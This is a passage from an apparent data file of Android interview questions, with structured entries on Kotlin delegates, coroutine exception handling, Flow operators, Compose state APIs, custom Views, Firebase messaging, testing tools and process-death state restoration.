    tags: [ 'architecture', 'mvc', 'mvp', 'mvvm', 'viewmodel', 'palo-alto' ],
    related: [ 'tech-46', 'tech-45', 'ds-1', 'tech-6' ],
    keyPoints: `- **MVC (Model-View-Controller)**:
  - Controller handles user input and updates Model
  - View and Controller both depend on Model
  - View updates when Model changes (Observer pattern)
  - Highest coupling to Android Framework (activities/fragments as Controller)
- **MVP (Model-View-Presenter)**:
  - Presenter holds a direct reference to a View interface
  - View is passive — forwards events to Presenter, Presenter calls back View methods
  - Testable: inject a mock View interface in unit tests
  - Downside: Presenter must manage View lifecycle; tight interface coupling
- **MVVM (Model-View-ViewModel)**:
  - ViewModel exposes observable state (\`StateFlow\`/\`LiveData\`); View observes — no direct reference
  - ViewModel survives config changes naturally, no View lifecycle concerns
  - Google Jetpack made MVVM idiomatic on Android
  - What belongs in each layer: **Model** = data + business logic (repositories); **ViewModel** = UI state, calls the repository, ideally no Android framework imports; **View** = renders observed state and forwards events to the VM
- **Decision Guide**:
  - MVC: Simple apps, learning Android basics
  - MVP: When you need better testability than MVC
  - MVVM: Default choice for modern Android apps (Jetpack Compose)`,
    answer: `- The axis that separates them is who holds a reference to whom — each step removes the logic layer's grip on the View
- Pick MVVM for new Android work: Jetpack's lifecycle support removes the Presenter's attach/detach bookkeeping
- Meet MVP in legacy code with respect — its View-interface contract is still perfectly testable`,
    followUp: `**Follow-up:** How does Jetpack Compose influence the choice between these patterns?
> Compose encourages MVVM or MVI due to its declarative nature and state hoisting principles. ViewModel works naturally with Compose's state management (remember, collectAsStateWithLifecycle)

**Asked as: Compare MVC, MVP, and MVVM architecture patterns in Android — what are the key differences and when to use each?**`,
    redFlags: `- Thinks MVC is obsolete for all Android development
- Believes MVP requires no interfaces or contracts
- Puts network calls directly in the Activity/Fragment and calls it "MVC"`,
  },
  {
    id: 'tech-76',
    type: 'technical',
    num: 76,
    difficulty: 'M',
    star: true,
    section: 'Kotlin',
    title: 'How do Kotlin property delegates work?',
    tags: [ 'kotlin', 'delegates', 'advanced' ],
    related: [ 'tech-1', 'tech-40' ],
    keyPoints: `- The \`by\` keyword delegates property \`get()\`/\`set()\` to a delegate object implementing \`getValue\`/\`setValue\`
- \`by lazy { }\`: computed once on first access, result cached. Thread-safe by default (\`SYNCHRONIZED\`). \`val\` only.
- \`by Delegates.observable(initial) { _, old, new -> }\`: calls the lambda on every assignment. Useful for change notifications.
- \`by Delegates.vetoable(initial) { _, old, new -> bool }\`: like observable but can reject the new value
- Custom delegate: implement \`ReadWriteProperty<R, T>\` (or \`ReadOnlyProperty\` for \`val\`)`,
    answer: `- \`by\` routes property get/set into \`getValue\`/\`setValue\`; custom: \`ReadWriteProperty\`
- \`by lazy\`: \`val\`-only, computes on first access and caches; SYNCHRONIZED by default
- \`Delegates.observable\` fires per assignment; \`vetoable\` can reject the incoming value`,
    followUp: `**Follow-up:** Why prefer \`by lazy\` over \`lateinit var\`?
> \`lazy\` is thread-safe, never throws \`UninitializedPropertyAccessException\`, and is \`val\` (immutable reference). \`lateinit var\` is mutable and throws if accessed before initialization.`,
    redFlags: `- Confuses \`lazy\` (computed on demand) with \`lateinit\` (initialized later by code)`,
  },
  {
    id: 'tech-77',
    type: 'technical',
    num: 77,
    difficulty: 'H',
    star: true,
    section: 'Concurrency',
    title: 'How do exceptions propagate in `launch` vs `async`?',
    tags: [ 'coroutines', 'concurrency', 'advanced', 'palo-alto' ],
    related: [ 'tech-14', 'tech-16', 'tech-17' ],
    keyPoints: `- \`launch\`: uncaught exceptions propagate immediately to the parent scope — crash the app or trigger \`CoroutineExceptionHandler\`
- \`async\`: the exception is stored in the \`Deferred\` and rethrown when \`.await()\` is called — wrap \`.await()\` in try/catch. **But** as a child of a regular \`Job\` (inside \`coroutineScope\`, or a scope built on \`Job()\`) the failure *also* cancels the parent and siblings immediately, whether or not anyone awaits; only under a \`SupervisorJob\` (e.g. \`viewModelScope\`) does it stay contained until \`await()\`
- \`CoroutineExceptionHandler\`: a \`CoroutineContext\` element that only works on a **root** coroutine (or a direct child of a supervisor) — handles uncaught exceptions from \`launch\`. Installed on a nested child it is ignored, because the child delegates to its parent. Does NOT catch exceptions from \`async\`.

\`\`\`kotlin
val handler = CoroutineExceptionHandler { _, e -> log(e) }
scope.launch(handler) { throw IOException() } // caught by handler

val d = scope.async { throw IOException() }   // NOT caught here
try { d.await() } catch (e: IOException) { }  // caught here
\`\`\``,
    answer: `- An exception escaping \`launch\` goes up at once — process crash or a \`CoroutineExceptionHandler\`
- \`async\` parks the failure in the \`Deferred\`; \`.await()\` rethrows it, so guard that call with try/catch
- The handler is a context element on a root coroutine and never sees failures coming from \`async\``,
    followUp: `**Follow-up:** What happens to siblings when one \`launch\` throws?
> With a regular \`Job\`, failure cancels the parent and all siblings. With \`SupervisorJob\`, siblings are independent.

**Follow-up:** How does exception handling differ between a child of supervisorScope and a child of a plain scope?`,
    redFlags: `- Wraps the \`launch\` body in try/catch and assumes all exceptions are handled
- Attaches \`CoroutineExceptionHandler\` to \`async\` expecting it to catch the exception`,
  },
  {
    id: 'tech-78',
    type: 'technical',
    num: 78,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: 'RxJava vs Kotlin Coroutines — why did the Android ecosystem shift?',
    tags: [ 'coroutines', 'rxjava', 'concurrency' ],
    related: [ 'tech-14', 'tech-136', 'tech-91' ],
    keyPoints: `- **RxJava**: reactive streams, rich operators (\`map\`, \`flatMap\`, \`zip\`, \`combineLatest\`), everything is \`Observable\`/\`Single\`/\`Completable\`. Steep learning curve; manual subscription lifecycle (\`CompositeDisposable\`).
- **Coroutines + Flow**: sequential-looking async code, simpler mental model, structured concurrency prevents leaks, first-class Kotlin support, \`Flow\` replaces \`Observable\`
- Why coroutines won: Google Jetpack adopted coroutines as default, simpler threading model, easier onboarding, no library overhead`,
    answer: `- RxJava: rich operators over \`Observable\`/\`Single\`, but a steep model and manual \`CompositeDisposable\`
- Coroutines read sequentially, are native Kotlin, and \`Flow\` replaces \`Observable\`; structure curbs leaks
- Jetpack made them the default, with simpler threading and no library dependency`,
    followUp: `**Follow-up:** Is RxJava dead?
> No — widely used in legacy codebases. Interop exists: \`flow.asObservable()\`, \`observable.asFlow()\`. New projects default to coroutines.`,
    redFlags: `- Thinks coroutines and RxJava are fully equivalent with no trade-offs`,
  },
  {
    id: 'tech-80',
    type: 'technical',
    num: 80,
    difficulty: 'M',
    star: true,
    section: 'Engineering',
    title: 'What do you test with Espresso vs unit tests?',
    tags: [ 'testing', 'espresso', 'ui' ],
    related: [ 'tech-23', 'tech-47' ],
    keyPoints: `- Espresso: Android UI testing framework — runs on a real device or emulator and drives actual UI interactions
- Core API: \`onView(matcher).perform(action).check(assertion)\`
  - \`ViewMatchers\`: \`withId(R.id.button)\`, \`withText("Submit")\`, \`isDisplayed()\`
  - \`ViewActions\`: \`click()\`, \`typeText("hello")\`, \`swipeUp()\`
  - \`ViewAssertions\`: \`matches(isDisplayed())\`, \`doesNotExist()\`
- Espresso auto-synchronizes with the main thread — waits for UI to be idle before each action

**Unit tests vs Espresso:**
- Unit tests: fast (JVM only, no device), test logic in isolation (ViewModel, Repository)
- Espresso: slow (emulator required), verifies real UI behavior end-to-end`,
    answer: `- Keep Espresso for user-journey and integration checks; put logic tests on the JVM
- Rely on its idle synchronisation — register idling resources instead of adding sleeps
- Fake the network and data layer so UI tests are deterministic`,
    followUp: `**Follow-up:** How do you test a screen that fetches data from the network?
> Replace the real repository with a fake via DI (Hilt test components). Espresso tests should never hit the real network.`,
    redFlags: `- Tries to use Espresso for business logic that belongs in unit tests
- Adds \`Thread.sleep()\` to fix flaky Espresso tests`,
  },
  {
    id: 'tech-81',
    type: 'technical',
    num: 81,
    difficulty: 'E',
    star: false,
    section: 'Engineering',
    title: 'What does JUnit 4 provide in Android tests?',
    tags: [ 'testing', 'junit' ],
    related: [ 'tech-23', 'tech-24' ],
    keyPoints: `- \`@Test\`: marks a method as a test case — JUnit runs it
- \`@Before\`: runs before each \`@Test\` — setup (instantiate the class under test, configure mocks)
- \`@After\`: runs after each \`@Test\` — teardown (close resources)
- \`@BeforeClass\` / \`@AfterClass\`: run once per class — for expensive one-time setup (e.g., in-memory DB creation)
- \`@Rule\`: applies a \`TestRule\` that wraps each test. Common rules:
  - \`InstantTaskExecutorRule\`: makes LiveData/Architecture Components execute synchronously
  - \`MainCoroutineRule\` (custom): calls \`Dispatchers.setMain(StandardTestDispatcher())\` before each test and \`Dispatchers.resetMain()\` after (the older \`TestCoroutineDispatcher\` is deprecated)`,
    answer: `- Keep per-test setup in \`@Before\` so tests never depend on each other's state
- Move reusable setup/teardown (Main dispatcher, LiveData executor, temp folders) into a \`TestRule\`, not a base class
- Reserve \`@BeforeClass\` for genuinely expensive one-time fixtures`,
    followUp: `**Follow-up:** What is the difference between \`@Rule\` and \`@ClassRule\`?
> \`@Rule\` wraps every test method; \`@ClassRule\` wraps the whole class once and must be a static field (in Kotlin, a \`@JvmField\` in a \`companion object\`). Use it for fixtures like a server or database that are expensive to start per test.`,
    redFlags: `- Shares mutable state between tests through fields that \`@Before\` doesn't reset
- Builds a deep test base-class hierarchy instead of composable rules`,
  },
  {
    id: 'tech-82',
    type: 'technical',
    num: 82,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'How does Firebase Cloud Messaging work?',
    tags: [ 'firebase', 'push-notifications', 'background' ],
    related: [ 'tech-30', 'tech-32' ],
    keyPoints: `- FCM delivery: your backend → FCM servers → Google Play Services → your app
- Two message types:
  - **Notification message**: FCM SDK displays it automatically when app is backgrounded. Delivered to \`onMessageReceived()\` only when foregrounded.
  - **Data message**: always delivered to \`FirebaseMessagingService.onMessageReceived()\` — your code handles display in all states
- Implement \`FirebaseMessagingService\`: override \`onMessageReceived(message)\` for foreground, and \`onNewToken(token)\` to push the device token to your server
- Device token: unique per device/install. Required to target a specific device.`,
    answer: `- Send data messages when the app must decide what to show; notification messages only for simple broadcast alerts
- Upload the token from \`onNewToken()\` every time — it changes on reinstall, restore and data clear
- Don't treat push as guaranteed delivery; sync real state on app open`,
    followUp: `**Follow-up:** What happens to data messages when the app is force-killed?
> High-priority data messages may wake the app. Normal priority may be delayed or dropped — not guaranteed.

**Follow-up:** How do foreground and background FCM messages differ in delivery?`,
    redFlags: `- Sends notification messages and is surprised \`onMessageReceived()\` never runs in the background
- Uses FCM as a reliable queue for business-critical state`,
  },
  {
    id: 'tech-83',
    type: 'technical',
    num: 83,
    difficulty: 'E',
    star: false,
    section: 'Jetpack',
    title: 'How do you log non-fatal issues to Crashlytics?',
    tags: [ 'firebase', 'debugging', 'monitoring' ],
    related: [ 'sd-15', 'tech-35', 'tech-9' ],
    keyPoints: `- Crashlytics: crash reporting SDK — automatically captures uncaught exceptions with stack trace, device info, and OS version
- Non-fatal: \`FirebaseCrashlytics.getInstance().recordException(throwable)\` — tracks caught exceptions without crashing
- Breadcrumbs: \`.log("User tapped checkout")\` — visible in the crash timeline
- Custom context: \`.setCustomKey("user_id", userId)\` — attached to every crash report for that session`,
    answer: `- Uncaught exceptions are collected automatically, along with stack, device, and OS data
- For a caught problem use \`recordException(throwable)\` — tracked without any crash
- \`.log(...)\` adds timeline breadcrumbs; \`.setCustomKey(...)\` attaches context to later reports`,
    followUp: `**Follow-up:** When would you use \`recordException\` instead of letting it crash?
> Caught exceptions you handle gracefully but want visibility into: network errors you retry silently, JSON parsing fallbacks, optional feature failures.

**Asked as: What is Firebase Crashlytics? How do you log non-fatal issues?**`,
    redFlags: `- Swallows exceptions in catch blocks without any logging`,
  },
  {
    id: 'tech-84',
    type: 'technical',
    num: 84,
    difficulty: 'E',
    star: false,
    section: 'Performance & Security',
    title: 'ktlint vs detekt: what is the difference?',
    tags: [ 'code-quality', 'linting', 'build' ],
    related: [ 'tech-111', 'tech-116' ],
    keyPoints: `- **ktlint**: enforces Kotlin code *formatting* — indentation, spacing, import ordering, brace placement. Auto-fixes with \`ktlintFormat\`.
- **detekt**: static analysis for code *quality* — finds code smells: excessive function length, magic numbers, naked \`!!\`, high complexity. Not about formatting.
- In CI: run both. \`ktlintCheck\` for style, \`detekt\` for quality.
- Both have Gradle plugins; gate CI builds on violations.`,
    answer: `- Run both — they catch different classes of problem, and neither replaces code review
- Auto-fix formatting so humans never discuss whitespace in review
- Baseline detekt on legacy code, then fail CI only on new issues`,
    followUp: `**Follow-up:** How do you auto-format on commit?
> Use the ktlint Gradle plugin's \`addKtlintCheckGitPreCommitHook\` task or a tool like \`lefthook\` to format staged files before each commit.

**Follow-up:** How does detekt differ from ktlint in what it checks?`,
    redFlags: `- Thinks formatting and static analysis are the same thing
- Suppresses detekt rules wholesale instead of tuning or baselining them`,
  },
  {
    id: 'tech-85',
    type: 'technical',
    num: 85,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'What problems does ConstraintLayout solve?',
    tags: [ 'ui', 'layouts', 'performance' ],
    related: [ 'tech-8', 'tech-34' ],
    keyPoints: `- ConstraintLayout creates a flat view hierarchy for complex layouts — avoids nested \`LinearLayout\`/\`RelativeLayout\` which cause multiple measure passes
- Each view is positioned by constraints (edges connected to parent or sibling views)
- **Chains**: group views along an axis and distribute space between them. Styles: \`spread\` (even spacing), \`spread_inside\` (space between, not at edges), \`packed\` (grouped together)
- **Guidelines**: invisible reference lines at a fixed dp or percentage from an edge — align multiple views to the same position
- **Barriers**: virtual line that tracks the edge of the largest referenced child — use when a sibling's size is dynamic (e.g., localized text of varying length)`,
    answer: `- Use ConstraintLayout to flatten a View-based screen that would otherwise nest several layouts
- Reach for barriers whenever sibling sizes are dynamic (localised text); guidelines for fixed proportions
- In Compose, use it only when Row/Column/Box genuinely can't express the relationships`,
    followUp: `**Follow-up:** When would you use MotionLayout?
> MotionLayout extends ConstraintLayout and adds transitions between constraint sets. Use for complex, multi-step animations coordinated across multiple views.

**Note:** In Compose-only projects, ConstraintLayout is largely replaced by \`Box\`, \`Row\`, \`Column\`.`,
    redFlags: `- Uses deeply nested \`LinearLayout\` stacks for complex UIs
- Hard-codes widths for localized labels instead of constraining to a barrier`,
  },
  {
    id: 'tech-86',
    type: 'technical',
    num: 86,
    difficulty: 'E',
    star: false,
    section: 'Android Core',
    title: 'What is the difference between `Parcelable` and `Serializable`?',
    tags: [ 'android', 'ipc', 'fundamentals', 'parcelable' ],
    related: [ 'tech-4', 'tech-28' ],
    keyPoints: `- **Serializable**: Java interface — no code needed, reflection-based. Very slow (~10x slower), generates garbage. Avoid in Android.
- **Parcelable**: Android-specific interface. Explicit \`writeToParcel()\` / \`createFromParcel()\`. Zero reflection, optimized for IPC/Binder. Use for \`Intent\` extras, \`Bundle\` args, and IPC.
- \`@Parcelize\` Kotlin plugin: auto-generates Parcelable boilerplate from data class properties — preferred approach.
- Rule: always use \`Parcelable\` (or \`@Parcelize\`) in Android. \`Serializable\` only when interoperating with Java libraries that require it.`,
    answer: `- \`Serializable\` leans on reflection — about 10x slower and garbage-heavy; avoid it
- \`Parcelable\` writes fields explicitly, reflection-free, built for Binder/IPC and Bundles
- \`@Parcelize\` removes the boilerplate; use \`Serializable\` only for Java interop`,
    followUp: `**Follow-up:** What's the difference between \`@Parcelize\` and implementing \`Parcelable\` manually?
> \`@Parcelize\` generates the boilerplate at compile time. Manual implementation gives more control (versioning, custom order) but is tedious and error-prone.`,
    redFlags: `- Uses \`Serializable\` everywhere because it's "easier"`,
  },
  {
    id: 'tech-88',
    type: 'technical',
    num: 88,
    difficulty: 'M',
    star: true,
    section: 'Concurrency',
    title: 'How do `Handler`, `Looper` and `MessageQueue` work together?',
    tags: [ 'threading', 'handler', 'looper', 'fundamentals' ],
    related: [ 'tech-13', 'tech-89' ],
    keyPoints: `- **Looper**: a thread-local infinite loop that continuously reads from a \`MessageQueue\`. The main thread has one by default (\`Looper.getMainLooper()\`). Background threads don't — you must call \`Looper.prepare()\` + \`Looper.loop()\` to add one.
- **MessageQueue**: a FIFO queue of \`Message\`/\`Runnable\` objects. One per Looper.
- **Handler**: posts \`Message\` or \`Runnable\` objects onto a \`MessageQueue\`. Always pass the Looper explicitly — \`Handler(Looper.getMainLooper())\` — the implicit no-arg \`Handler()\` constructor (bound to the current thread's Looper) is deprecated because it crashes or binds to the wrong thread.
  - \`handler.post { }\` — runs on the handler's thread
  - \`handler.postDelayed({ }, delayMs)\` — delayed execution

Classic pattern to update UI from a background thread:
\`\`\`kotlin
Handler(Looper.getMainLooper()).post { updateUI() }
\`\`\``,
    answer: `- A \`Looper\` is a thread-bound infinite loop draining one \`MessageQueue\`; only main gets one automatically
- Give a background thread one via \`Looper.prepare()\` plus \`Looper.loop()\`
- A \`Handler\` posts to its thread queue; \`Handler(Looper.getMainLooper()).post { }\` reaches UI`,
    followUp: `**Follow-up:** Why are coroutines preferred over \`Handler\` for async work today?
> \`Handler\` is low-level and verbose. Coroutines with \`withContext(Dispatchers.Main)\` achieve the same thread switch with structured concurrency, cancellation, and cleaner syntax.

**Follow-up:** How do Handler, Looper and MessageQueue relate to the main thread?`,
    redFlags: `- Confuses \`Handler\` (dispatcher) with \`Looper\` (loop mechanism)
- Would call \`Handler\` on a background thread without \`Looper.prepare()\``,
  },
  {
    id: 'tech-89',
    type: 'technical',
    num: 89,
    difficulty: 'M',
    star: false,
    section: 'Concurrency',
    title: 'What is `viewModelScope` vs `lifecycleScope` vs `GlobalScope`?',
    tags: [ 'coroutines', 'viewmodel', 'lifecycle', 'scope' ],
    related: [ 'tech-13', 'tech-14', 'tech-17' ],
    keyPoints: `- **\`viewModelScope\`**: tied to the ViewModel's lifecycle. Auto-cancelled when \`ViewModel.onCleared()\` is called (Activity/Fragment finished). Best for data loading and business logic in ViewModels.
- **\`lifecycleScope\`**: tied to a \`LifecycleOwner\` (Activity or Fragment). Auto-cancelled when the owner is destroyed. Use with \`repeatOnLifecycle(STARTED)\` to safely collect Flows in UI.
- **\`GlobalScope\`**: tied to the app process — never cancelled automatically. Almost always wrong in UI code. Causes leaks if a coroutine outlives its UI. Only for truly fire-and-forget app-level work (rare).

\`\`\`kotlin
// ViewModel — safe
viewModelScope.launch { repo.fetchData() }

// Fragment — safe Flow collection
lifecycleScope.launch {
    repeatOnLifecycle(Lifecycle.State.STARTED) {
        viewModel.uiState.collect { render(it) }
    }
}
\`\`\``,
    answer: `- Pick the scope whose lifetime matches the work: data loading in \`viewModelScope\`, UI collection in \`lifecycleScope\` + \`repeatOnLifecycle\`
- If the work must outlive the screen, it belongs in WorkManager or an injected app scope — not \`GlobalScope\`
- Treat any \`GlobalScope\` in review as a bug until proven otherwise`,
    followUp: `**Follow-up:** What's the difference between \`launchWhenStarted\` and \`repeatOnLifecycle\`?
> \`launchWhenStarted\` (now deprecated) suspends collection when stopped but keeps the coroutine alive, so the upstream keeps producing. \`repeatOnLifecycle\` cancels the inner block on stop and relaunches on start — safer, avoids retaining upstream work.`,
    redFlags: `- Uses \`GlobalScope\` in UI code
- Collects Flow in Fragment without \`repeatOnLifecycle\` — stale updates while backgrounded`,
  },
  {
    id: 'tech-91',
    type: 'technical',
    num: 91,
    difficulty: 'H',
    star: true,
    section: 'Kotlin',
    title: 'Which Flow operators do you use, and when?',
    tags: [ 'flow', 'operators', 'coroutines', 'advanced', 'palo-alto' ],
    related: [ 'tech-136', 'tech-117', 'tech-140' ],
    keyPoints: `- **\`map\` / \`filter\` / \`onEach\`**: per-value transforms and side effects; \`distinctUntilChanged\` drops consecutive duplicates (StateFlow already does this)
- **\`debounce(ms)\`**: emits a value only after the source has been quiet for \`ms\` — search-as-you-type input; \`sample(ms)\` instead emits the latest value on a fixed tick
- **\`flatMapLatest\`**: maps each emission to a new Flow, cancels the previous inner Flow when a new emission arrives. Classic use: search queries — new keystroke cancels the in-flight API call. Its siblings: \`flatMapConcat\` (one inner flow at a time, in order) and \`flatMapMerge\` (inner flows concurrently)
- **\`combine\`**: collects the latest value from N Flows and emits whenever any of them emits. All Flows must have emitted at least once.
- **\`zip\`**: pairs emissions from two Flows one-to-one. Waits for both to emit before producing a pair — slower Flow dictates pace.
- **\`buffer\`**: adds a buffer between producer and collector so they run concurrently. Producer doesn't wait for collector to finish processing.
- **\`conflate\`**: drops intermediate emissions if collector is too slow — only processes the latest. Useful for UI updates where stale frames are irrelevant.

\`\`\`kotlin
// flatMapLatest: cancel in-flight search on new keystroke
searchQuery
    .debounce(300)
    .flatMapLatest { query -> repo.search(query) }
    .collect { updateResults(it) }
\`\`\``,
    answer: `- \`map\` transforms each value, \`debounce\` waits for quiet (search input), \`flatMapLatest\` cancels the previous inner flow on each new value
- \`combine\` re-emits on any source using each latest value (all must emit once); \`zip\` pairs values 1:1 at the slower pace
- \`buffer\` lets the producer run ahead; \`conflate\` keeps only the latest when collection lags`,
    followUp: `**Follow-up:** When would you use \`flatMapLatest\` vs \`combine\`?
> \`flatMapLatest\`: a dependent request where only the newest input matters (search query → results). \`combine\`: independent state streams merged into one UI state (filters + items + loading flag).

**Follow-up:** When would you use \`conflate\` vs \`buffer\`?
> \`conflate\` drops intermediate values — fine for UI state where only the latest matters. \`buffer\` keeps all values but decouples producer from consumer speed.

**Follow-up:** What are the key Flow operators for handling bursts of input?`,
    redFlags: `- Only knows \`map\` and \`filter\`
- Uses \`flatMapMerge\`/\`flatMapConcat\` for search and shows results for a stale query
- Confuses \`zip\` (1:1 pairing) with \`combine\` (latest from all)`,
  },
  {
    id: 'tech-92',
    type: 'technical',
    num: 92,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'What is `derivedStateOf` and when should you use it?',
    tags: [ 'compose', 'state', 'performance', 'recomposition' ],
    related: [ 'tech-120', 'tech-108', 'tech-93' ],
    keyPoints: `- \`derivedStateOf { }\`: creates a Compose state object whose value is only recalculated when the **State objects read inside the lambda** change — not every time the enclosing composable recomposes.
- Inputs must be snapshot \`State\` reads to be tracked. A plain parameter captured inside \`remember { derivedStateOf { } }\` is frozen at its first value — pass it as a \`remember\` key (\`remember(items) { derivedStateOf { ... } }\`) or read it through \`rememberUpdatedState\`.
- Without it: the derived computation runs on every recomposition. With it: recomposition only triggers downstream when the **result** actually changes.
- Use when: a derived value is expensive to compute, or its inputs change more frequently than the derived value.

\`\`\`kotlin
// Plain expression — fine: cheap, and changes as often as its inputs
val isButtonEnabled = someList.isNotEmpty() && inputText.isNotBlank()

// Classic fit: a threshold over fast-changing state
val listState = rememberLazyListState()
val showScrollToTop by remember {
    derivedStateOf { listState.firstVisibleItemIndex > 0 }   // recomposes only when the Boolean flips
}
\`\`\``,
    answer: `- Builds a \`State\` recomputed only when state read inside its lambda changes, not each host recomposition
- Without it the expression reruns on each recomposition; with it only a changed result propagates
- Pay for it when deriving is costly or inputs churn far faster than the derived value`,
    followUp: `**Follow-up:** Is \`remember { derivedStateOf { } }\` always better than a plain calculation?
> No — it has overhead. Only worthwhile when inputs change frequently but the result changes rarely, or the computation is expensive. For simple one-liners that always match input changes, plain code is cleaner.`,
    redFlags: `- Uses it everywhere without understanding the cost
- Doesn't wrap it in \`remember { }\` — loses the caching benefit`,
  },
  {
    id: 'tech-93',
    type: 'technical',
    num: 93,
    difficulty: 'M',
    star: true,
    section: 'Jetpack',
    title: 'When do you use `CompositionLocal`?',
    tags: [ 'compose', 'compositionlocal', 'theming', 'state' ],
    related: [ 'tech-108', 'tech-92', 'tech-13' ],
    keyPoints: `- \`CompositionLocal\`: implicit data-passing mechanism in Compose — provides a value at a point in the tree that any descendant can read without explicit parameter passing.
- Defined with \`compositionLocalOf { defaultValue }\` (the default factory runs when no Provider is in scope — it does not throw unless the factory itself throws) or \`staticCompositionLocalOf\` (for values that change rarely — doesn't track reads).
- Invalidation differs: when a \`compositionLocalOf\` value changes, only the scopes that read \`.current\` recompose; changing a \`staticCompositionLocalOf\` value recomposes the **entire content** of its \`CompositionLocalProvider\` — cheap reads, expensive changes (that is why \`LocalContext\` and \`LocalLifecycleOwner\` are static).
- Reads are scoped like any state read: only the composables that read \`.current\` take a dependency, which is the same narrow recomposition scoping the runtime applies to \`State\` (tech-108).
- Provided via \`CompositionLocalProvider(LocalX provides value) { ... }\` and read with \`LocalX.current\`.
- Built-in examples: \`LocalContext\`, \`LocalDensity\`, \`LocalContentColor\`, \`LocalFocusManager\`

\`\`\`kotlin
val LocalUserPrefs = compositionLocalOf<UserPrefs> { error("No UserPrefs provided") }

// Provide in parent
CompositionLocalProvider(LocalUserPrefs provides prefs) {
    ChildScreen() // reads LocalUserPrefs.current anywhere below
}
\`\`\``,
    answer: `- Declare via \`compositionLocalOf { default }\`; with no provider above, that default factory executes
- Descendants read it via \`LocalX.current\` — no parameter plumbing; \`LocalDensity\` ships built in
- \`staticCompositionLocalOf\` skips read tracking, so use it only for values that rarely change`,
    followUp: `**Follow-up:** When should you NOT use \`CompositionLocal\`?
> Avoid for data that legitimately flows through the UI — use explicit params instead. CompositionLocal makes data flow implicit and harder to trace or test. Reserve it for cross-cutting concerns that many composables need but shouldn't be in every signature: theme, locale, analytics, image loader.`,
    redFlags: `- Uses CompositionLocal to avoid passing parameters — creates hidden dependencies
- Passes screen or business data (a user, a cart) through a CompositionLocal instead of state hoisting
- Uses \`compositionLocalOf\` for a value that never changes (should be \`staticCompositionLocalOf\`)`,
  },
  {
    id: 'tech-94',
    type: 'technical',
    num: 94,
    difficulty: 'M',
    star: true,
    section: 'Android Core',
    title: 'How do you build a custom View?',
    tags: [ 'custom-view', 'canvas', 'ui', 'drawing' ],
    related: [ 'tech-85', 'tech-34', 'tech-208' ],
    keyPoints: `- Extend \`View\` (or a subclass), then override the three key callbacks:
- **\`onMeasure(widthSpec, heightSpec)\`**: calculate your view's desired size. Call \`setMeasuredDimension(w, h)\`. Respect \`MeasureSpec\` modes: \`EXACTLY\` (fixed size), \`AT_MOST\` (wrap), \`UNSPECIFIED\` (unconstrained).
- **\`onLayout(changed, l, t, r, b)\`**: position children — only relevant for custom \`ViewGroup\`.
- **\`onDraw(canvas: Canvas)\`**: draw content using \`Paint\`. Common calls: \`drawRect\`, \`drawCircle\`, \`drawText\`, \`drawPath\`, \`drawBitmap\`.
- Declare XML attributes in \`res/values/attrs.xml\` as \`<declare-styleable>\` and read with \`context.obtainStyledAttributes()\`.
- **\`invalidate()\`**: triggers \`onDraw\` (visual update, no re-measure). **\`requestLayout()\`**: triggers full measure + layout + draw pass.`,
    answer: `- \`onMeasure\`: handle \`EXACTLY\`/\`AT_MOST\`/\`UNSPECIFIED\`, call \`setMeasuredDimension\`
- \`onLayout\` positions children (ViewGroups only); \`onDraw\` renders onto a \`Canvas\`
- \`invalidate()\` re-draws; \`requestLayout()\` re-runs measure, layout, and draw`,
    followUp: `**Follow-up:** What's the difference between \`invalidate()\` and \`requestLayout()\`?
> \`invalidate()\` only redraws — runs \`onDraw\` without re-measuring. Use when visual state changes but size doesn't (color change). \`requestLayout()\` forces full re-measure — use when size could change.

**Follow-up:** How do you create a custom View that avoids allocations in onDraw?`,
    redFlags: `- Allocates \`Paint\` or \`Bitmap\` objects inside \`onDraw\` — GC pressure every frame
- Calls \`requestLayout()\` when \`invalidate()\` would suffice`,
  },
  {
    id: 'tech-95',
    type: 'technical',
    num: 95,
    difficulty: 'H',
    star: true,
    section: 'Android Core',
    title: 'What is process death, and how do you restore state?',
    tags: [ 'process-death', 'state', 'savedstatehandle', 'lifecycle', 'viewmodel', 'advanced', 'notion' ],
    related: [ 'tech-6', 'tech-12', 'tech-155', 'tech-53' ],
    keyPoints: `- Android can kill an app's process at any time when backgrounded (to reclaim memory). When the user returns, Android recreates the Activity stack from scratch using the saved instance state.
- It is the whole process: the \`Application\`, statics, singletons, in-memory caches and running coroutines are gone, not just the current screen. The low-memory killer picks victims by process importance (\`oom_adj\`): a cached process with nothing visible goes first.
- Not the same as the user swiping the task away from Recents or force-stopping: that is treated as "I'm done" — the saved state is discarded and the next launch starts fresh. Not a crash either: a crash is visible immediately, while process death is silent and only noticed when the user returns, expecting to land exactly where they were.
- Not a configuration change: rotation keeps the process and the ViewModel; process death keeps neither.
- **What survives**: the \`Bundle\` from \`onSaveInstanceState\` (OSIS). Must be serializable, < ~1MB — only small, lightweight UI state belongs there (selected tab, scroll position, typed text).
- **What does NOT survive**: ViewModel instances, in-memory cache, coroutine state, any runtime objects.
- **\`SavedStateHandle\`**: injected into ViewModel automatically by Jetpack. A key-value store backed by \`onSaveInstanceState\`. Survives both config changes and process death — ViewModel-scoped, yet Bundle-backed.
- **Compose**: \`rememberSaveable\` is the composable-level equivalent — it writes into the same saved-state Bundle.
- **Large data**: don't carry it through the Bundle. Save an ID only and reload from the DB on restore.
- **Not reconstructible** (a long form draft, an in-progress upload): give it a durable home — Room/DataStore for drafts, WorkManager for the upload — because \`SavedStateHandle\` is not a persistence layer.

| Scenario | ViewModel | OSIS / SavedStateHandle |
|---|---|---|
| Rotation | ✅ | ✅ |
| Process death | ❌ | ✅ |
| Large objects | ✅ | ❌ (1MB limit) |

\`\`\`kotlin
class SearchViewModel(private val state: SavedStateHandle) : ViewModel() {
    // Saved and restored across process death, exposed as a Flow
    val query: StateFlow<String> = state.getStateFlow("query", "")
    fun onQueryChange(q: String) { state["query"] = q }
    // Compose-state alternative (@SavedStateHandleSaveableApi):
    // var draft by state.saveable { mutableStateOf("") }
}
\`\`\`

- **Testing process death**: background the app, run \`adb shell am kill <package>\` (it only kills a backgrounded process), then return via Recents; Android Studio's "Terminate Application" does the same. Developer Options → "Don't keep activities" only destroys activities — statics and singletons survive — so it tests saved-state restoration, not a true process death.`,
    answer: `- Design every screen assuming its process will die in the background — rotation passing is not proof
- Rule of thumb: ids, query text and selections go in \`SavedStateHandle\`; everything heavier gets re-fetched
- Make a process-death round trip part of the test plan for any screen holding user input`,
